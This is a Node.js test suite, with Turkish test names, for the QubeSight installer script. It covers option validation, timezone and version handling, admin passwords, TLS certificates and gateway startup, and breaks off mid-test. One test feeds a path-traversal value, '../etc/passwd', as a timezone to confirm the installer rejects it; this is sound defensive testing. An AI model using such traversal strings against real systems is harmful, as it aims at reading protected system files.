// install.sh options added for the wizard: --set, --progress, --defer-gateway / --start-gateway, QUBESIGHT_ADMIN_PASSWORD, --web.
// A fake docker is used (test/fixtures/shim/docker); real Docker is not touched.
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import net from 'node:net';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, it } from 'node:test';
import { PRESENT, REPO, freePorts, makeSandbox, runInstall } from './helpers.mjs';

const boxes = [];
afterEach(() => { while (boxes.length) boxes.pop().cleanup(); });
async function box(env) {
  const b = await makeSandbox(env);
  boxes.push(b);
  return b;
}
const setPorts = (b, extra = {}) => Object.entries({ ...b.defaultPorts, ...extra }).flatMap(([k, v]) => ['--set', `${k}=${v}`]);
const markers = (out) => out.split('\n').filter((l) => l.startsWith('##QS ')).map((l) => l.slice(5));
const stageLines = (out) => markers(out).filter((m) => m.startsWith('stage ')).map((m) => m.slice(6));

describe('install.sh --help', () => {
  it('yeni seçenekleri anlatır', async () => {
    const b = await box();
    const r = await runInstall(b, ['--help']);
    assert.equal(r.code, 0);
    for (const flag of ['--set KEY=VALUE', '--progress', '--defer-gateway', '--start-gateway', '--web', 'QUBESIGHT_ADMIN_PASSWORD', '--no-tls', '--tls-cert FILE', 'GATEWAY_TLS_EXTRA_HOSTS']) assert.ok(r.stdout.includes(flag), `${flag} yardımda yok`);
  });
});

describe('--set', () => {
  it('izin verilmeyen anahtar, geçersiz port/adres/proje adı/saat dilimi reddedilir; .env yazılmaz', async () => {
    const b = await box();
    for (const [pair, re] of [
      ['BOOTSTRAP_ADMIN_PASSWORD=x', /izin verilen anahtarlar/],
      ['UI_PORT=0', /1 ile 65535/],
      ['UI_PORT=70000', /1 ile 65535/],
      ['UI_PORT=abc', /sayı/],
      ['BIND_PUBLIC=host', /IPv4/],
      ['COMPOSE_PROJECT_NAME=Bad Name', /küçük harf/],
      ['TZ=Europe/Is tanbul', /saat dilimi/],
      ['NOEQUALS', /KEY=DEĞER biçiminde/],
    ]) {
      const r = await runInstall(b, ['--yes', '--no-start', '--set', pair]);
      assert.equal(r.code, 1, `${pair} reddedilmeli`);
      assert.match(r.stderr, re, pair);
    }
    assert.equal(b.readEnv(), '', 'doğrulama hatasında .env oluşmamalı');
  });

  it('yeni kurulum --set TZ verilmezse sunucunun saat dilimini yazar; verilen TZ ve var olan kurulumun TZ\'si korunur (2.0.108)', async () => {
    // Previously the template's Europe/Istanbul stayed: on a UTC server in us-east-1 the product's screen times were Istanbul.
    const b = await box();
    const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)], { QS_TEST_HOST_TZ: 'America/Denver' });
    assert.equal(r.code, 0, r.stderr);
    assert.match(b.readEnv(), /^TZ=America\/Denver$/m);
    const again = await runInstall(b, ['--yes', '--no-start'], { QS_TEST_HOST_TZ: 'Asia/Tokyo' });
    assert.equal(again.code, 0, again.stderr);
    assert.match(b.readEnv(), /^TZ=America\/Denver$/m, 'var olan kurulumun saat dilimi değişmemeli');
    const b2 = await box();
    assert.equal((await runInstall(b2, ['--yes', '--no-start', ...setPorts(b2), '--set', 'TZ=Europe/Berlin'], { QS_TEST_HOST_TZ: 'America/Denver' })).code, 0);
    assert.match(b2.readEnv(), /^TZ=Europe\/Berlin$/m);
    const b3 = await box();
    assert.equal((await runInstall(b3, ['--yes', '--no-start', ...setPorts(b3)], { QS_TEST_HOST_TZ: '../etc/passwd' })).code, 0);
    assert.match(b3.readEnv(), /^TZ=UTC$/m, 'geçersiz ad UTC olur');
  });

  it('ürünün varsayılan dili: --language yazılır; yeni kurulumda verilmezse sunucunun yerel ayarı (tr* → tr, diğer en); var olan kurulum değişmez (2.0.108)', async () => {
    const b = await box();
    assert.equal((await runInstall(b, ['--yes', '--no-start', ...setPorts(b)], { LANG: 'C.UTF-8', LC_ALL: '', LC_MESSAGES: '' })).code, 0);
    assert.match(b.readEnv(), /^QUBESIGHT_DEFAULT_LANGUAGE=en$/m);
    assert.equal((await runInstall(b, ['--yes', '--no-start'], { LANG: 'tr_TR.UTF-8', LC_ALL: '', LC_MESSAGES: '' })).code, 0);
    assert.match(b.readEnv(), /^QUBESIGHT_DEFAULT_LANGUAGE=en$/m, 'var olan kurulumda yerel ayar dili değiştirmez');
    assert.equal((await runInstall(b, ['--yes', '--no-start', '--language', 'tr'])).code, 0);
    assert.match(b.readEnv(), /^QUBESIGHT_DEFAULT_LANGUAGE=tr$/m, '--language açık seçimdir');
    const b2 = await box();
    assert.equal((await runInstall(b2, ['--yes', '--no-start', ...setPorts(b2)], { LANG: 'tr_TR.UTF-8', LC_ALL: '', LC_MESSAGES: '' })).code, 0);
    assert.match(b2.readEnv(), /^QUBESIGHT_DEFAULT_LANGUAGE=tr$/m);
    const bad = await runInstall(await box(), ['--yes', '--no-start', ...setPorts(b2), '--language', 'de']);
    assert.notEqual(bad.code, 0);
    assert.match(bad.stderr, /--language tr ya da en/);
    assert.match(fs.readFileSync(path.join(REPO, 'docker-compose.yml'), 'utf8'), /QUBESIGHT_DEFAULT_LANGUAGE=\$\{QUBESIGHT_DEFAULT_LANGUAGE:-\}/, 'control-plane bu değeri almalı');
  });

  it('geçerli ayarlar .env\'ye yazılır (var olan değerin üzerine)', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b, { UI_PORT: 45123 }), '--set', 'COMPOSE_PROJECT_NAME=qsfake', '--set', 'BIND_PUBLIC=127.0.0.1', '--set', 'TZ=UTC']);
    assert.equal(r.code, 0, r.stderr);
    const env = b.readEnv();
    assert.match(env, /^UI_PORT=45123$/m);
    assert.match(env, /^COMPOSE_PROJECT_NAME=qsfake$/m);
    assert.match(env, /^BIND_PUBLIC=127\.0\.0\.1$/m);
    assert.match(env, /^TZ=UTC$/m);
    const again = await runInstall(b, ['--yes', '--no-start', '--set', 'UI_PORT=45124']);
    assert.equal(again.code, 0);
    assert.match(b.readEnv(), /^UI_PORT=45124$/m);
  });
});

describe('sürüm', () => {
  it('yeni kurulum sürümü VERSION dosyasından alır (şablondaki eski değer kullanılmaz); var olan kurulumun sürümüne dokunulmaz', async () => {
    // Lab, Oct 27: QUBESIGHT_VERSION=2.0.0 was left in the template; a new install from a 2.0.2 directory came up with 2.0.0 images.
    const b = await box();
    const version = fs.readFileSync(path.join(b.dir, 'VERSION'), 'utf8').trim();
    const ex = path.join(b.dir, '.env.example');
    fs.writeFileSync(ex, fs.readFileSync(ex, 'utf8').replace(/^QUBESIGHT_VERSION=.*$/m, 'QUBESIGHT_VERSION=1.0.0'));
    const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    assert.match(b.readEnv(), new RegExp(`^QUBESIGHT_VERSION=${version.replace(/\./g, '\\.')}$`, 'm'));
    // On a patch-managed install the update service writes the version: re-running install.sh does not change it.
    fs.writeFileSync(path.join(b.dir, '.env'), b.readEnv().replace(/^QUBESIGHT_VERSION=.*$/m, 'QUBESIGHT_VERSION=9.9.9'));
    const again = await runInstall(b, ['--yes', '--no-start']);
    assert.equal(again.code, 0, again.stderr);
    assert.match(b.readEnv(), /^QUBESIGHT_VERSION=9\.9\.9$/m);
  });

  it('yamasız kurulumda daha yeni paketin install.sh\'ı sürümü pakete geçirir; yamalı (QUBESIGHT_RELEASE) ya da daha yeni sürümlü kuruluma dokunmaz', async () => {
    // 2.0.140 clean install test, scenario F: install.sh of the 2.0.140 bundle ran over a 2.0.139 install, the images were loaded but
    // .env stayed at 2.0.139 and the components kept running with the old images.
    const b = await box();
    const version = fs.readFileSync(path.join(b.dir, 'VERSION'), 'utf8').trim();
    assert.equal((await runInstall(b, ['--yes', '--no-start', ...setPorts(b)])).code, 0);
    const setVersion = (v) => fs.writeFileSync(path.join(b.dir, '.env'), b.readEnv().replace(/^QUBESIGHT_VERSION=.*$/m, `QUBESIGHT_VERSION=${v}`));
    setVersion('1.0.0');
    const up = await runInstall(b, ['--yes', '--no-start']);
    assert.equal(up.code, 0, up.stderr);
    assert.match(b.readEnv(), new RegExp(`^QUBESIGHT_VERSION=${version.replace(/\./g, '\\.')}$`, 'm'), 'older unpatched install moves to the package version');
    setVersion('1.0.0');
    fs.appendFileSync(path.join(b.dir, '.env'), 'QUBESIGHT_RELEASE=1.0.0\n');
    assert.equal((await runInstall(b, ['--yes', '--no-start'])).code, 0);
    assert.match(b.readEnv(), /^QUBESIGHT_VERSION=1\.0\.0$/m, 'patch-managed install keeps its version (the updater owns it)');
  });
});

describe('--progress', () => {
  it('aşama satırları sırayla yazılır, sonuç satırı adresleri taşır; bayraksız çalıştırmada hiç yazılmaz', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--progress', '--public-host', '192.0.2.7', '--admin-user', 'opsadmin', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    assert.deepEqual(stageLines(r.stdout), [
      'checks start', 'checks ok', 'config start', 'sizing skip', 'config ok', 'ports start', 'ports ok', 'images skip', 'build start', 'build ok', 'start start', 'start ok', 'health start', 'health ok', 'verify start', 'verify ok',
    ]);
    const result = markers(r.stdout).find((m) => m.startsWith('result '));
    assert.ok(result.includes(`ui_url=https://192.0.2.7:${b.defaultPorts.UI_PORT}`), result);
    assert.ok(result.includes('tls=on') && result.includes('tls_source=self-signed') && result.includes('tls_fingerprint=AA:BB:CC:DD'), result);
    assert.ok(result.includes('admin_user=opsadmin') && result.includes('admin_login=200') && result.includes('gateway=running'));

    const quiet = await box();
    const q = await runInstall(quiet, ['--yes', ...setPorts(quiet)]);
    assert.equal(q.code, 0, q.stderr);
    assert.ok(!q.stdout.includes('##QS'), 'bayraksız çalıştırmada makine satırları görünmemeli');
    assert.match(q.stdout, /QubeSight kurulumu tamamlandı/);
  });

  it('QS_PROGRESS=1 ortam değişkeni de açar; hata aşaması "fail" satırıyla bildirilir', async () => {
    const b = await box({ FAKE_DOCKER_FAIL: 'build' });
    const r = await runInstall(b, ['--yes', ...setPorts(b)], { QS_PROGRESS: '1' });
    assert.equal(r.code, 1);
    const lines = stageLines(r.stdout);
    assert.ok(lines.includes('build start'));
    assert.ok(lines.some((l) => l.startsWith('build fail ')), `build fail satırı yok: ${lines.join(' | ')}`);
    assert.ok(!lines.includes('start start'), 'derleme başarısızsa servisler başlatılmamalı');
    assert.match(r.stderr, /docker compose build başarısız/);
  });

  it('kayıt defterine ulaşılamazsa (DNS) ve bu sürümün imajları yüklüyse derleme atlanıp hazır imajlarla devam edilir', async () => {
    const b = await box({ FAKE_DOCKER_FAIL: 'build_dns', FAKE_DOCKER_IMAGES: 'qubesight/ui:fake' });
    // --build: a build was requested even though the images are ready (a run without the flag never builds with ready images; see the test below).
    const r = await runInstall(b, ['--yes', '--progress', '--build', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    const lines = stageLines(r.stdout);
    assert.ok(lines.includes('build skip'), lines.join(' | '));
    assert.ok(lines.includes('start ok'), 'servisler başlatılmalı');
    assert.match(r.stderr + r.stdout, /imajları sunucuda hazır olduğundan onlarla devam/);
  });

  it('kayıt defterine ulaşılamaz ve imaj eksikse; ya da derleme koddan düşerse hazır imajla devam EDİLMEZ', async () => {
    const noImg = await box({ FAKE_DOCKER_FAIL: 'build_dns' });
    const a = await runInstall(noImg, ['--yes', ...setPorts(noImg)]);
    assert.equal(a.code, 1);
    assert.match(a.stderr, /şu imajlar da bu sunucuda yok: qubesight\/ui:fake/);
    assert.match(a.stderr, /docker compose build başarısız/);
    const codeErr = await box({ FAKE_DOCKER_FAIL: 'build', FAKE_DOCKER_IMAGES: 'qubesight/ui:fake' });
    const c = await runInstall(codeErr, ['--yes', '--build', ...setPorts(codeErr)]);
    assert.equal(c.code, 1, 'derleme hatası koddan geliyorsa eski imajla sürmemeli');
    assert.match(c.stderr, /docker compose build başarısız/);
  });

  it('--no-build derleme aşamasını atlar; --no-start yalnızca yapılandırır', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--progress', '--no-build', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    assert.ok(stageLines(r.stdout).includes('build skip'));
    assert.ok(!b.calls().includes('compose build'), 'imajlar derlenmemeli');
    const c = await box();
    const n = await runInstall(c, ['--yes', '--progress', '--no-start', ...setPorts(c)]);
    assert.equal(n.code, 0);
    assert.ok(markers(n.stdout).includes('result mode=no_start'));
    assert.ok(!c.ran('up_ui'));
  });

  it('beklenen TPS verilirse boyutlandırma aşaması çalışır ve sınırlar .env\'ye yazılır', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--progress', '--expected-tps', '5000', '--ingest-path', 'syslog', '--sql-profile', 'simple', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    const lines = stageLines(r.stdout);
    assert.ok(lines.includes('sizing start') && lines.includes('sizing ok'));
    const env = b.readEnv();
    assert.match(env, /^EXPECTED_TPS=5000$/m);
    assert.match(env, /^CLICKHOUSE_MEMORY=\d+G$/m);
  });
});

describe('ilk yönetici parolası', () => {
  it('QUBESIGHT_ADMIN_PASSWORD .env\'ye yazılır, çıktıda görünmez; üretilen parola yalnızca verilmediğinde üretilir', async () => {
    const b = await box();
    const pw = 'Zor-Parola-2026!xyz';
    const r = await runInstall(b, ['--yes', ...setPorts(b)], { QUBESIGHT_ADMIN_PASSWORD: pw });
    assert.equal(r.code, 0, r.stderr);
    assert.ok(b.readEnv().includes(`BOOTSTRAP_ADMIN_PASSWORD=${pw}`));
    assert.ok(!r.stdout.includes(pw) && !r.stderr.includes(pw), 'parola çıktıya sızmamalı');
    assert.ok(!/İlk parola/.test(r.stdout), 'verilen parola için "İlk parola" bloğu yazılmamalı');
    const generated = await box();
    const g = await runInstall(generated, ['--yes', ...setPorts(generated)]);
    assert.match(g.stdout, /İlk parola\s+Qs-/);
  });

  it('boşluk, tırnak, $, # ya da \\ içeren ve 12 karakterden kısa parolalar reddedilir', async () => {
    for (const bad of ['Cok Guzel Parola 1!', 'Sifre$Degeri-123456', 'Dies#Parola-123456', "Tirnak'Parola-12345", 'Kısa-1!']) {
      const b = await box();
      const r = await runInstall(b, ['--yes', ...setPorts(b)], { QUBESIGHT_ADMIN_PASSWORD: bad });
      assert.equal(r.code, 1, `${bad} reddedilmeli`);
      assert.match(r.stderr, /QUBESIGHT_ADMIN_PASSWORD/);
    }
  });

  it('var olan .env parolası ortam değişkeniyle ezilmez', async () => {
    const b = await box();
    await runInstall(b, ['--yes', '--no-start', ...setPorts(b)], { QUBESIGHT_ADMIN_PASSWORD: 'Ilk-Parola-2026!abc' });
    const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)], { QUBESIGHT_ADMIN_PASSWORD: 'Ikinci-Parola-2026!abc' });
    assert.equal(r.code, 0);
    assert.ok(b.readEnv().includes('BOOTSTRAP_ADMIN_PASSWORD=Ilk-Parola-2026!abc'));
    assert.ok(!b.readEnv().includes('Ikinci-Parola'));
  });
});

describe('--defer-gateway / --start-gateway', () => {
  it('ön kapı ertelenir, UI portu dolu olsa da çakışma sayılmaz; --start-gateway yalnızca ön kapıyı başlatır', async () => {
    const b = await box();
    const holder = net.createServer();
    await new Promise((resolve) => holder.listen(0, '0.0.0.0', resolve));
    const uiPort = holder.address().port;
    try {
      const blocked = await runInstall(b, ['--yes', '--progress', ...setPorts(b, { UI_PORT: uiPort })]);
      assert.equal(blocked.code, 1, 'ertelenmeden dolu UI portu çakışma sayılmalı');
      assert.match(blocked.stderr, /UI_PORT/);

      const c = await box();
      const deferred = await runInstall(c, ['--yes', '--progress', '--defer-gateway', ...setPorts(c, { UI_PORT: uiPort })]);
      assert.equal(deferred.code, 0, deferred.stderr);
      assert.ok(markers(deferred.stdout).find((m) => m.startsWith('result ')).includes('gateway=deferred'));
      assert.ok(c.ran('up_ui') && c.ran('up_control-plane') && !c.ran('up_gateway'), 'ön kapı hariç her şey başlamalı');
      assert.match(deferred.stdout, /ön kapı henüz başlatılmadı/);
      assert.ok(c.calls().includes('--scale gateway=0'));

      const started = await runInstall(c, ['--yes', '--progress', '--start-gateway']);
      assert.equal(started.code, 0, started.stderr);
      assert.ok(c.ran('up_gateway'));
      assert.ok(stageLines(started.stdout).includes('gateway ok'));
      assert.ok(markers(started.stdout).some((m) => m.startsWith('result ui_url=https://') && m.includes('tls=on') && m.includes('tls_fingerprint=')), markers(started.stdout).join(' | '));
    } finally {
      holder.close();
    }
  });

  it('--start-gateway .env yoksa anlaşılır hata verir; başarısız başlatma "gateway fail" satırı yazar', async () => {
    const b = await box();
    const none = await runInstall(b, ['--yes', '--progress', '--start-gateway']);
    assert.equal(none.code, 1);
    assert.match(none.stderr, /\.env bulunamadı/);
    const c = await box({ FAKE_DOCKER_FAIL_ONCE: 'gateway' });
    assert.equal((await runInstall(c, ['--yes', '--defer-gateway', ...setPorts(c)])).code, 0);
    const failed = await runInstall(c, ['--yes', '--progress', '--start-gateway']);
    assert.equal(failed.code, 1);
    assert.ok(stageLines(failed.stdout).some((l) => l.startsWith('gateway fail ')));
    assert.match(failed.stderr, /port is already allocated|başlatılamadı/);
  });
});

describe('--web', () => {
  it('Node.js yoksa anlaşılır hata verir', async () => {
    const b = await box();
    const r = await runInstall(b, ['--web'], { PATH: '/usr/bin:/bin' });
    // If /usr/bin/node exists on the system (rare) this test is meaningless.
    if (r.code === 0) return;
    assert.equal(r.code, 1);
    assert.match(r.stderr, /Node\.js/);
  });
});

describe('HTTPS (GATEWAY_TLS, --no-tls, --tls-cert/--tls-key)', () => {
  const CERT = '-----BEGIN CERTIFICATE-----\nMIIBfake\n-----END CERTIFICATE-----\n';
  const KEY = '-----BEGIN PRIVATE KEY-----\nMIIBfake\n-----END PRIVATE KEY-----\n';
  const put = (dir, name, text) => {
    const f = path.join(dir, name);
    fs.writeFileSync(f, text);
    return f;
  };

  it('varsayılan: HTTPS açık, ayrı yönetim belirteci üretilir (yeniden çalıştırmada değişmez), adlar sertifikaya yazılır', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--progress', '--public-host', 'qs.example.test', '--set', 'GATEWAY_TLS_EXTRA_HOSTS=alias.example.test,192.0.2.7', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    const env = b.readEnv();
    assert.match(env, /^GATEWAY_TLS=on$/m);
    const token = env.match(/^GATEWAY_TLS_TOKEN=([0-9a-f]{64})$/m)?.[1];
    assert.ok(token, 'GATEWAY_TLS_TOKEN 64 onaltılık karakter olmalı');
    assert.notEqual(token, env.match(/^GATEWAY_ADMIN_TOKEN=(.*)$/m)[1], 'belirteçler farklı olmalı');
    const hosts = env.match(/^GATEWAY_TLS_HOSTS=(.*)$/m)[1].split(',');
    for (const h of ['qs.example.test', 'alias.example.test', '192.0.2.7']) assert.ok(hosts.includes(h), `${h} sertifika adlarında yok: ${hosts}`);
    assert.equal(new Set(hosts).size, hosts.length, 'adlar tekrarsız olmalı');
    // re-run: the token is kept, the name list is merged
    const again = await runInstall(b, ['--yes', '--no-start', '--set', 'GATEWAY_TLS_EXTRA_HOSTS=third.example.test']);
    assert.equal(again.code, 0, again.stderr);
    const env2 = b.readEnv();
    assert.equal(env2.match(/^GATEWAY_TLS_TOKEN=(.*)$/m)[1], token);
    const hosts2 = env2.match(/^GATEWAY_TLS_HOSTS=(.*)$/m)[1].split(',');
    for (const h of ['qs.example.test', 'alias.example.test', 'third.example.test']) assert.ok(hosts2.includes(h), `${h}: ${hosts2}`);
    // verification is done over HTTPS, the token appears in no docker command line
    assert.match(b.calls(), /curl -sk .*https:\/\/gateway:8080\/_qs\/healthz/);
    assert.match(b.calls(), /https:\/\/gateway:8080\/api\/v1\/auth\/login/);
    assert.ok(!b.calls().includes(token), 'yönetim belirteci docker komut satırına sızmamalı');
    assert.match(r.stdout, /Arayüz\s+https:\/\//);
    assert.match(r.stdout, /Sertifika\s+self-signed · SHA-256 AA:BB:CC:DD/);
  });

  it('yönetici parolası hiçbir docker komut satırında görünmez (giriş denemesi gövdeyi standart girdiden okur)', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--public-host', '192.0.2.7', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    const password = b.readEnv().match(/^BOOTSTRAP_ADMIN_PASSWORD=(.+)$/m)?.[1];
    assert.ok(password && password.length >= 12, 'üretilen yönetici parolası .env içinde olmalı');
    assert.match(b.calls(), /auth\/login/, 'giriş denemesi yapılmalı');
    assert.match(b.calls(), /--data-binary @-/, 'gövde standart girdiden okunmalı');
    assert.ok(!b.calls().includes(password), 'yönetici parolası docker komut satırına sızmamalı (ps ile görünürdü)');
    assert.ok(!r.stdout.includes(password) || /parola/i.test(r.stdout), 'parola yalnız özet çıktısında (kullanıcıya) gösterilebilir');
  });

  it('secrets/tls dizini 0755 olarak hazırlanır (ön kapı ayrıcalıksız kullanıcıyla okur)', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    const st = fs.statSync(path.join(b.dir, 'secrets', 'tls'));
    assert.ok(st.isDirectory());
    assert.equal(st.mode & 0o777, 0o755);
    assert.equal(fs.statSync(path.join(b.dir, 'secrets')).mode & 0o777, 0o700, 'üst dizin 0700 kalmalı');
  });

  it('--no-tls: düz HTTP; --with-tls geri açar; yardım ve özet buna göre', async () => {
    const b = await box();
    const off = await runInstall(b, ['--yes', '--progress', '--no-tls', ...setPorts(b)]);
    assert.equal(off.code, 0, off.stderr);
    assert.match(b.readEnv(), /^GATEWAY_TLS=off$/m);
    const result = markers(off.stdout).find((m) => m.startsWith('result '));
    assert.ok(result.includes('ui_url=http://') && result.includes('tls=off') && !result.includes('tls_fingerprint'), result);
    assert.match(off.stdout, /düz HTTP \(GATEWAY_TLS=off\)/);
    assert.ok(!b.calls().includes('https://gateway'), 'TLS kapalıyken https denetimi yapılmamalı');
    const on = await runInstall(b, ['--yes', '--no-start', '--with-tls']);
    assert.equal(on.code, 0, on.stderr);
    assert.match(b.readEnv(), /^GATEWAY_TLS=on$/m);
    // can also be given with --set, but only on|off
    const bad = await runInstall(b, ['--yes', '--no-start', '--set', 'GATEWAY_TLS=maybe']);
    assert.equal(bad.code, 1);
    assert.match(bad.stderr, /on ya da off/);
    const viaSet = await runInstall(b, ['--yes', '--no-start', '--set', 'GATEWAY_TLS=off']);
    assert.equal(viaSet.code, 0);
    assert.match(b.readEnv(), /^GATEWAY_TLS=off$/m);
  });

  it('var olan eski bir .env (HTTPS ayarları yok) yeniden çalıştırmada HTTPS ve belirteç kazanır; var olan değerlere dokunulmaz', async () => {
    const b = await box();
    fs.writeFileSync(path.join(b.dir, '.env'), 'COMPOSE_PROJECT_NAME=qsold\nGATEWAY_ADMIN_TOKEN=old-admin-token\nBOOTSTRAP_ADMIN_PASSWORD=Eski-Parola-2026!abc\n');
    const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    const env = b.readEnv();
    assert.match(env, /^GATEWAY_TLS=on$/m);
    assert.match(env, /^GATEWAY_TLS_TOKEN=[0-9a-f]{64}$/m);
    assert.match(env, /^GATEWAY_ADMIN_TOKEN=old-admin-token$/m);
    assert.match(env, /^BOOTSTRAP_ADMIN_PASSWORD=Eski-Parola-2026!abc$/m);
  });

  it('--tls-cert/--tls-key: dosyalar secrets/tls içine 0644 ile kopyalanır; göreli yollar çağıranın dizinine göre çözülür', async () => {
    const b = await box();
    const elsewhere = fs.mkdtempSync(path.join(fs.realpathSync(b.dir), '..', 'qs-cert-'));
    try {
      put(elsewhere, 'my.crt', CERT);
      put(elsewhere, 'my.key', KEY);
      const r = await runInstall(b, ['--yes', '--no-start', '--tls-cert', 'my.crt', '--tls-key', path.join(elsewhere, 'my.key'), ...setPorts(b)], {}, { cwd: elsewhere });
      assert.equal(r.code, 0, r.stderr + r.stdout);
      for (const [name, text] of [['server.crt', CERT], ['server.key', KEY]]) {
        const f = path.join(b.dir, 'secrets', 'tls', name);
        assert.equal(fs.readFileSync(f, 'utf8'), text);
        assert.equal(fs.statSync(f).mode & 0o777, 0o644, `${name} ayrıcalıksız kullanıcı için okunabilir olmalı`);
      }
      assert.match(r.stdout, /secrets\/tls\/ içine kopyalandı/);
    } finally {
      fs.rmSync(elsewhere, { recursive: true, force: true });
    }
  });

  it('--tls-cert/--tls-key hataları: tek başına, eksik dosya, PEM olmayan, parolalı anahtar, --no-tls ile birlikte; .env yazılmaz', async () => {
    const b = await box();
    const crt = put(b.dir, 'ok.crt', CERT);
    const key = put(b.dir, 'ok.key', KEY);
    const enc = put(b.dir, 'enc.key', '-----BEGIN ENCRYPTED PRIVATE KEY-----\nMIIBfake\n-----END ENCRYPTED PRIVATE KEY-----\n');
    const legacyEnc = put(b.dir, 'legacy.key', '-----BEGIN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-256-CBC,AB\n\nMIIB\n-----END RSA PRIVATE KEY-----\n');
    const junk = put(b.dir, 'junk.txt', 'merhaba');
    for (const [args, re] of [
      [['--tls-cert', crt], /birlikte verilmeli/],
      [['--tls-key', key], /birlikte verilmeli/],
      [['--tls-cert', path.join(b.dir, 'yok.crt'), '--tls-key', key], /okunamıyor/],
      [['--tls-cert', junk, '--tls-key', key], /PEM biçiminde bir sertifika/],
      [['--tls-cert', crt, '--tls-key', junk], /özel anahtar/],
      [['--tls-cert', crt, '--tls-key', enc], /parola korumalı/],
      [['--tls-cert', crt, '--tls-key', legacyEnc], /parola korumalı/],
      [['--no-tls', '--tls-cert', crt, '--tls-key', key], /birlikte kullanılamaz/],
    ]) {
      const r = await runInstall(b, ['--yes', '--no-start', ...args]);
      assert.equal(r.code, 1, `${args.join(' ')} reddedilmeli`);
      assert.match(r.stderr, re, args.join(' '));
    }
    assert.equal(b.readEnv(), '', 'doğrulama hatasında .env oluşmamalı');
  });

  it('verilen sertifika ön kapıca kullanılmadıysa kurulum uyarır (ama başarısız olmaz); kullanıldıysa uyarmaz', async () => {
    const b = await box({ FAKE_DOCKER_TLS_SOURCE: 'self-signed' });
    const crt = put(b.dir, 'ok.crt', CERT);
    const key = put(b.dir, 'ok.key', KEY);
    const r = await runInstall(b, ['--yes', '--tls-cert', crt, '--tls-key', key, ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    assert.match(r.stderr, /Verdiğiniz sertifika uygulanmadı/);
    const c = await box({ FAKE_DOCKER_TLS_SOURCE: 'installer' });
    const crt2 = put(c.dir, 'ok.crt', CERT);
    const key2 = put(c.dir, 'ok.key', KEY);
    const r2 = await runInstall(c, ['--yes', '--tls-cert', crt2, '--tls-key', key2, ...setPorts(c)]);
    assert.equal(r2.code, 0, r2.stderr);
    assert.ok(!/uygulanmadı/.test(r2.stderr), r2.stderr);
    assert.match(r2.stdout, /Sertifika\s+installer/);
  });

  it('ön kapının HTTPS\'i yanıt vermiyorsa kurulum başarısız olur (tam kurulumda da, --start-gateway\'de de)', async () => {
    const b = await box({ FAKE_DOCKER_HTTPS: 'down' });
    const r = await runInstall(b, ['--yes', '--progress', ...setPorts(b)]);
    assert.equal(r.code, 1);
    assert.match(r.stderr, /HTTPS yanıt vermiyor/);
    assert.ok(stageLines(r.stdout).some((l) => l.startsWith('verify fail ')), stageLines(r.stdout).join(' | '));
    const c = await box({ FAKE_DOCKER_HTTPS: 'down' });
    assert.equal((await runInstall(c, ['--yes', '--defer-gateway', ...setPorts(c)])).code, 0, 'ertelenen kurulumda ön kapı henüz yok, HTTPS denetlenmez');
    const started = await runInstall(c, ['--yes', '--progress', '--start-gateway']);
    assert.equal(started.code, 1);
    assert.match(started.stderr, /HTTPS yanıt vermiyor|arayüze ulaşamıyor/);
    // if TLS is off https is never asked
    const d = await box({ FAKE_DOCKER_HTTPS: 'down' });
    assert.equal((await runInstall(d, ['--yes', '--no-tls', ...setPorts(d)])).code, 0);
  });
});

describe('podman + CNI', () => {
  it('CNI altyapısında iç ağları "internal" olmadan kuran override yazılır ve uyarılır; Docker\'da yazılmaz; kullanıcının kendi override\'ına dokunulmaz', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)], { FAKE_DOCKER_NETWORK_BACKEND: 'cni' });
    assert.equal(r.code, 0, r.stderr);
    const ov = fs.readFileSync(path.join(b.dir, 'docker-compose.override.yml'), 'utf8');
    assert.match(ov, /qubesight:podman-cni/);
    assert.match(ov, /metadata_private:\n {4}internal: false/);
    assert.match(ov, /ops_private:\n {4}internal: false/);
    // Reverse-path check is loosened for services on multiple networks: otherwise replies to external connections are dropped (lab, Oct 25).
    for (const svc of ['control-plane', 'worker', 'snmp-trap', 'gateway']) {
      assert.match(ov, new RegExp(`\n  ${svc}:\n {4}sysctls:\n {6}net\\.ipv4\\.conf\\.all\\.rp_filter: 2\n`));
    }
    assert.match(r.stderr, /Podman CNI ağ altyapısı algılandı/);
    // An old version of a file we wrote (marked) is rewritten: old installs get the fix.
    fs.writeFileSync(path.join(b.dir, 'docker-compose.override.yml'), '# qubesight:podman-cni — eski\nnetworks: {}\n');
    const refresh = await runInstall(b, ['--yes', '--no-start'], { FAKE_DOCKER_NETWORK_BACKEND: 'cni' });
    assert.equal(refresh.code, 0, refresh.stderr);
    assert.match(fs.readFileSync(path.join(b.dir, 'docker-compose.override.yml'), 'utf8'), /rp_filter: 2/);
    const again = await runInstall(b, ['--yes', '--no-start'], { FAKE_DOCKER_NETWORK_BACKEND: 'cni' });
    assert.equal(again.code, 0, again.stderr);
    assert.doesNotMatch(again.stderr, /kendi docker-compose.override.yml/);

    const docker = await box();
    const d = await runInstall(docker, ['--yes', '--no-start', ...setPorts(docker)]);
    assert.equal(d.code, 0, d.stderr);
